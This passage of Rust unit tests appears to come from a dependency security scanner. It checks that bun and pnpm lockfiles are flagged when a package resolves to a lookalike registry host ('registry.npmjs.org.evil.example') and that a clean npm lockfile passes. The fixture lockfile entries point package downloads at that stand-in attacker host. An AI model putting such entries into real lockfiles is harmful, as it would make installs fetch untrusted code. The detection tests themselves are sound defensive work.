            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"bun@1.3.0"}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("bun.lock"),
            r#"{
                "lockfileVersion": 1,
                "packages": {
                    "@scope/package": [
                        "@scope/package@1.0.0",
                        "https://registry.npmjs.org/@scope/package/-/package-1.0.0.tgz",
                        {},
                        "sha512-example"
                    ],
                    "remote": [
                        "remote@1.0.0",
                        "https://registry.npmjs.org.evil.example/remote.tgz",
                        {},
                        "sha512-example"
                    ]
                }
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
                && finding.evidence.as_deref()
                    == Some("https://registry.npmjs.org.evil.example/remote.tgz")
        }));
        assert!(!report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("@scope/package")
        }));
    }

    #[test]
    fn pnpm_parser_handles_v9_entries_and_sources() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"pnpm@9.0.0"}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("pnpm-lock.yaml"),
            "lockfileVersion: '9.0'\npackages:\n  '@scope/package@1.0.0':\n    resolution:\n      tarball: https://registry.npmjs.org/@scope/package/-/package-1.0.0.tgz\n  remote@1.0.0:\n    resolution:\n      tarball: https://registry.npmjs.org.evil.example/remote.tgz\nsnapshots:\n  remote@1.0.0: {}\n",
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("remote")
        }));
        assert!(!report.findings.iter().any(|finding| {
            finding.kind == SecurityFindingKind::UntrustedDependency
                && finding.package.as_deref() == Some("@scope/package")
        }));
    }

    #[test]
    fn package_lock_v1_dependency_tree_is_supported() {
        let temp_dir = TempDir::new().unwrap();
        fs::write(
            temp_dir.path().join("package.json"),
            r#"{"name":"demo","packageManager":"npm@10.0.0"}"#,
        )
        .unwrap();
        fs::write(
            temp_dir.path().join("package-lock.json"),
            r#"{
                "lockfileVersion": 1,
                "dependencies": {
                    "@scope/package": {
                        "version": "1.0.0",
                        "resolved": "https://registry.npmjs.org/@scope/package/-/package-1.0.0.tgz"
                    }
                }
            }"#,
        )
        .unwrap();

        let report = scan(temp_dir.path(), &[Ecosystem::Node]).unwrap();
        assert!(report.findings.is_empty());
        assert!(report.lockfiles.iter().any(|check| {
            check.kind == LockfileKind::PackageLockJson && check.status == LockfileStatus::Clean
        }));
    }
}
